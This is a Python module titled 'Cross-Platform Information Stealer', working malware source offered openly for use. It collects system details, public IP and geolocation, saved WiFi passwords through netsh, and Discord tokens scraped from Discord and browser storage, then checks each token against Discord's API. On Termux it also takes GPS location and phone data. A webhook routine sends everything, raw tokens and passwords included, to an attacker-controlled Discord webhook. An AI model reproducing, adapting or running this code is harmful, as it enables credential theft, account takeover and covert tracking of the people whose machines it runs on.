"""
Cross-Platform Information Stealer
"""

import os
import re
import json
import socket
import platform
import subprocess
import requests
from datetime import datetime

from .platform_detect import PLATFORM
from .utils import Utils

class InfoStealer:
    """Cross-platform information gathering"""
    
    def __init__(self):
        self.info = {}
        self.temp_dir = Utils.get_temp_dir()
        self.platform = PLATFORM
    
    def get_system_info(self):
        """Get basic system information"""
        try:
            self.info['hostname'] = socket.gethostname()
            self.info['platform'] = self.platform.get_summary()['platform']
            self.info['architecture'] = platform.machine()
            self.info['processor'] = platform.processor() or 'Unknown'
            
            # Get username
            try:
                self.info['username'] = os.getlogin()
            except:
                self.info['username'] = os.environ.get('USER', os.environ.get('USERNAME', 'Unknown'))
            
            # Get local IP
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                s.connect(("8.8.8.8", 80))
                self.info['local_ip'] = s.getsockname()[0]
                s.close()
            except:
                self.info['local_ip'] = '127.0.0.1'
            
            # RAM info
            try:
                import psutil
                ram = psutil.virtual_memory()
                self.info['ram_total'] = Utils.format_size(ram.total)
                self.info['ram_used'] = Utils.format_size(ram.used)
                self.info['ram_percent'] = f"{ram.percent}%"
            except:
                pass
            
            # Disk info
            try:
                import psutil
                if PLATFORM.is_windows:
                    disk = psutil.disk_usage('C:\\')
                else:
                    disk = psutil.disk_usage('/')
                self.info['disk_total'] = Utils.format_size(disk.total)
                self.info['disk_free'] = Utils.format_size(disk.free)
            except:
                pass
            
        except Exception as e:
            self.info['system_error'] = str(e)
        
        return self.info
    
    def get_public_ip_info(self):
        """Get public IP and geolocation"""
        try:
            response = requests.get('http://ip-api.com/json/?fields=66846719', timeout=10)
            data = response.json()
            
            self.info['public_ip'] = data.get('query', 'N/A')
            self.info['country'] = data.get('country', 'N/A')
            self.info['region'] = data.get('regionName', 'N/A')
            self.info['city'] = data.get('city', 'N/A')
            self.info['zip'] = data.get('zip', 'N/A')
            self.info['lat'] = data.get('lat', 'N/A')
            self.info['lon'] = data.get('lon', 'N/A')
            self.info['timezone'] = data.get('timezone', 'N/A')
            self.info['isp'] = data.get('isp', 'N/A')
            self.info['org'] = data.get('org', 'N/A')
            self.info['is_vpn'] = data.get('proxy', False) or data.get('hosting', False)
            self.info['is_mobile'] = data.get('mobile', False)
            
        except Exception as e:
            self.info['ip_error'] = str(e)
        
        return self.info
    
    def get_wifi_passwords(self):
        """Get saved WiFi passwords (Windows only for now)"""
        wifi_list = []
        
        if not PLATFORM.is_windows:
            self.info['wifi_passwords'] = [{'note': 'WiFi extraction requires Windows or root on Linux'}]
            return wifi_list
        
        try:
            profiles_data = subprocess.check_output(
                'netsh wlan show profiles',
                shell=True, stderr=subprocess.DEVNULL
            ).decode('utf-8', errors='ignore')
            
            profiles = re.findall(r"All User Profile\s*:\s*(.*)", profiles_data)
            
            for profile in profiles:
                profile = profile.strip()
                try:
                    password_data = subprocess.check_output(
                        f'netsh wlan show profile "{profile}" key=clear',
                        shell=True, stderr=subprocess.DEVNULL
                    ).decode('utf-8', errors='ignore')
                    
                    password_match = re.search(r"Key Content\s*:\s*(.*)", password_data)
                    password = password_match.group(1).strip() if password_match else "[Open/No Password]"
                    
                    auth_match = re.search(r"Authentication\s*:\s*(.*)", password_data)
                    auth = auth_match.group(1).strip() if auth_match else "Unknown"
                    
                    wifi_list.append({
                        'ssid': profile,
                        'password': password,
                        'security': auth
                    })
                except:
                    wifi_list.append({
                        'ssid': profile,
                        'password': '[Failed]',
                        'security': 'Unknown'
                    })
        
        except Exception as e:
            wifi_list.append({'error': str(e)})
        
        self.info['wifi_passwords'] = wifi_list
        return wifi_list
    
    def get_discord_tokens(self):
        """Extract Discord tokens from various sources"""
        tokens = []
        checked = set()
        
        # Define paths based on platform
        if PLATFORM.is_windows:
            appdata = os.environ.get('APPDATA', '')
            localappdata = os.environ.get('LOCALAPPDATA', '')
            
            paths = {
                'Discord': os.path.join(appdata, 'Discord', 'Local Storage', 'leveldb'),
                'Discord Canary': os.path.join(appdata, 'discordcanary', 'Local Storage', 'leveldb'),
                'Discord PTB': os.path.join(appdata, 'discordptb', 'Local Storage', 'leveldb'),
                'Chrome': os.path.join(localappdata, 'Google', 'Chrome', 'User Data', 'Default', 'Local Storage', 'leveldb'),
                'Brave': os.path.join(localappdata, 'BraveSoftware', 'Brave-Browser', 'User Data', 'Default', 'Local Storage', 'leveldb'),
                'Edge': os.path.join(localappdata, 'Microsoft', 'Edge', 'User Data', 'Default', 'Local Storage', 'leveldb'),
                'Opera': os.path.join(appdata, 'Opera Software', 'Opera Stable', 'Local Storage', 'leveldb'),
                'Opera GX': os.path.join(appdata, 'Opera Software', 'Opera GX Stable', 'Local Storage', 'leveldb'),
            }
        
        elif PLATFORM.is_linux or PLATFORM.is_termux:
            home = os.path.expanduser('~')
            
            paths = {
                'Discord': os.path.join(home, '.config', 'discord', 'Local Storage', 'leveldb'),
                'Discord Canary': os.path.join(home, '.config', 'discordcanary', 'Local Storage', 'leveldb'),
                'Discord PTB': os.path.join(home, '.config', 'discordptb', 'Local Storage', 'leveldb'),
                'Chrome': os.path.join(home, '.config', 'google-chrome', 'Default', 'Local Storage', 'leveldb'),
                'Chromium': os.path.join(home, '.config', 'chromium', 'Default', 'Local Storage', 'leveldb'),
                'Brave': os.path.join(home, '.config', 'BraveSoftware', 'Brave-Browser', 'Default', 'Local Storage', 'leveldb'),
            }
        else:
            paths = {}
        
        token_patterns = [
            r'[\w-]{24}\.[\w-]{6}\.[\w-]{27}',
            r'[\w-]{24}\.[\w-]{6}\.[\w-]{38}',
            r'mfa\.[\w-]{84}'
        ]
        
        for source, path in paths.items():
            if not os.path.exists(path):
                continue
            
            try:
                for file_name in os.listdir(path):
                    if file_name.endswith(('.log', '.ldb')):
                        file_path = os.path.join(path, file_name)
                        try:
                            with open(file_path, 'r', errors='ignore') as f:
                                content = f.read()
                                for pattern in token_patterns:
                                    for token in re.findall(pattern, content):
                                        if token not in checked:
                                            checked.add(token)
                                            # Validate token
                                            token_info = self._validate_token(token)
                                            if token_info:
                                                tokens.append({
                                                    'source': source,
                                                    'token': token,
                                                    'username': token_info.get('username', 'Unknown'),
                                                    'email': token_info.get('email', 'Unknown'),
                                                    'phone': token_info.get('phone', 'None'),
                                                    'nitro': token_info.get('premium_type', 0) > 0
                                                })
                        except:
                            pass
            except:
                pass
        
        self.info['discord_tokens'] = tokens
        return tokens
    
    def _validate_token(self, token):
        """Validate Discord token and get user info"""
        try:
            headers = {'Authorization': token}
            response = requests.get(
                'https://discord.com/api/v9/users/@me',
                headers=headers,
                timeout=5
            )
            if response.status_code == 200:
                return response.json()
        except:
            pass
        return None
    
    def get_termux_info(self):
        """Get Termux/Android specific info"""
        if not PLATFORM.is_termux:
            return {}
        
        termux_info = {}
        
        try:
            # Battery info
            result = subprocess.run(['termux-battery-status'], capture_output=True, text=True, timeout=5)
            if result.returncode == 0:
                termux_info['battery'] = json.loads(result.stdout)
        except:
            pass
        
        try:
            # Device info
            result = subprocess.run(['termux-info'], capture_output=True, text=True, timeout=5)
            if result.returncode == 0:
                termux_info['device_info'] = result.stdout
        except:
            pass
        
        try:
            # Location (requires permission)
            result = subprocess.run(['termux-location', '-p', 'network'], capture_output=True, text=True, timeout=10)
            if result.returncode == 0:
                termux_info['location'] = json.loads(result.stdout)
        except:
            pass
        
        try:
            # Phone info
            result = subprocess.run(['termux-telephony-deviceinfo'], capture_output=True, text=True, timeout=5)
            if result.returncode == 0:
                termux_info['telephony'] = json.loads(result.stdout)
        except:
            pass
        
        self.info['termux'] = termux_info
        return termux_info
    
    def collect_all(self):
        """Collect all available information"""
        self.get_system_info()
        self.get_public_ip_info()
        self.get_wifi_passwords()
        self.get_discord_tokens()
        
        if PLATFORM.is_termux:
            self.get_termux_info()
        
        return self.info
    
    def send_to_webhook(self, webhook_url):
        """Send collected info to Discord webhook"""
        try:
            # Main system embed
            embed = {
                "title": f"🎯 New Connection: {self.info.get('hostname', 'Unknown')}",
                "color": 0x00FF00,
                "fields": [
                    {"name": "👤 User", "value": f"`{self.info.get('username', 'N/A')}`", "inline": True},
                    {"name": "💻 Platform", "value": f"`{self.info.get('platform', 'N/A')}`", "inline": True},
                    {"name": "🔧 Arch", "value": f"`{self.info.get('architecture', 'N/A')}`", "inline": True},
                    {"name": "🌐 Public IP", "value": f"`{self.info.get('public_ip', 'N/A')}`", "inline": True},
                    {"name": "🔌 Local IP", "value": f"`{self.info.get('local_ip', 'N/A')}`", "inline": True},
                    {"name": "🏢 ISP", "value": f"`{self.info.get('isp', 'N/A')}`", "inline": True},
                    {"name": "📍 Location", "value": f"`{self.info.get('city', 'N/A')}, {self.info.get('region', 'N/A')}, {self.info.get('country', 'N/A')}`", "inline": False},
                    {"name": "🗺️ Coords", "value": f"`{self.info.get('lat', 'N/A')}, {self.info.get('lon', 'N/A')}`", "inline": True},
                    {"name": "⏰ Timezone", "value": f"`{self.info.get('timezone', 'N/A')}`", "inline": True},
                ],
                "footer": {"text": f"VPN: {self.info.get('is_vpn', 'N/A')} | Mobile: {self.info.get('is_mobile', 'N/A')}"},
                "timestamp": datetime.utcnow().isoformat()
            }
            
            # Add RAM/Disk if available
            if 'ram_total' in self.info:
                embed['fields'].append({"name": "💾 RAM", "value": f"`{self.info.get('ram_total', 'N/A')}`", "inline": True})
            if 'disk_total' in self.info:
                embed['fields'].append({"name": "💿 Disk", "value": f"`{self.info.get('disk_total', 'N/A')}`", "inline": True})
            
            # Add feature availability
            features = PLATFORM.features
            available = [k for k, v in features.items() if v]
            embed['fields'].append({"name": "🔧 Features", "value": f"`{', '.join(available) if available else 'None'}`", "inline": False})
            
            requests.post(webhook_url, json={"embeds": [embed]})
            
            # WiFi passwords embed
            wifi_list = self.info.get('wifi_passwords', [])
            if wifi_list and not any('error' in w or 'note' in w for w in wifi_list):
                wifi_text = ""
                for wifi in wifi_list[:15]:
                    wifi_text += f"**{wifi.get('ssid', 'N/A')}**: `{wifi.get('password', 'N/A')}` ({wifi.get('security', '')})\n"
                
                if wifi_text:
                    wifi_embed = {
                        "title": "📶 WiFi Passwords",
                        "description": wifi_text[:4000],
                        "color": 0x3498db
                    }
                    requests.post(webhook_url, json={"embeds": [wifi_embed]})
            
            # Discord tokens embed
            for token_info in self.info.get('discord_tokens', [])[:5]:
                token_embed = {
                    "title": f"🎮 Discord Token ({token_info.get('source', 'Unknown')})",
                    "color": 0x7289da,
                    "fields": [
                        {"name": "User", "value": f"`{token_info.get('username', 'N/A')}`", "inline": True},
                        {"name": "Email", "value": f"`{token_info.get('email', 'N/A')}`", "inline": True},
                        {"name": "Phone", "value": f"`{token_info.get('phone', 'N/A')}`", "inline": True},
                        {"name": "Nitro", "value": f"`{token_info.get('nitro', False)}`", "inline": True},
                        {"name": "Token", "value": f"```{token_info.get('token', 'N/A')}```", "inline": False},
                    ]
                }
                requests.post(webhook_url, json={"embeds": [token_embed]})
            
            # Termux-specific embed
            if PLATFORM.is_termux and 'termux' in self.info:
                termux_data = self.info['termux']
                termux_embed = {
                    "title": "📱 Android/Termux Info",
                    "color": 0x4CAF50,
                    "fields": []
                }
                
                if 'battery' in termux_data:
                    battery = termux_data['battery']
                    termux_embed['fields'].append({
                        "name": "🔋 Battery",
                        "value": f"`{battery.get('percentage', 'N/A')}% ({battery.get('status', 'N/A')})`",
                        "inline": True
                    })
                
                if 'location' in termux_data:
                    loc = termux_data['location']
                    termux_embed['fields'].append({
                        "name": "📍 GPS Location",
                        "value": f"`{loc.get('latitude', 'N/A')}, {loc.get('longitude', 'N/A')}`",
                        "inline": False
                    })
                
                if termux_embed['fields']:
                    requests.post(webhook_url, json={"embeds": [termux_embed]})
                    
        except Exception as e:
            print(f"Webhook error: {e}")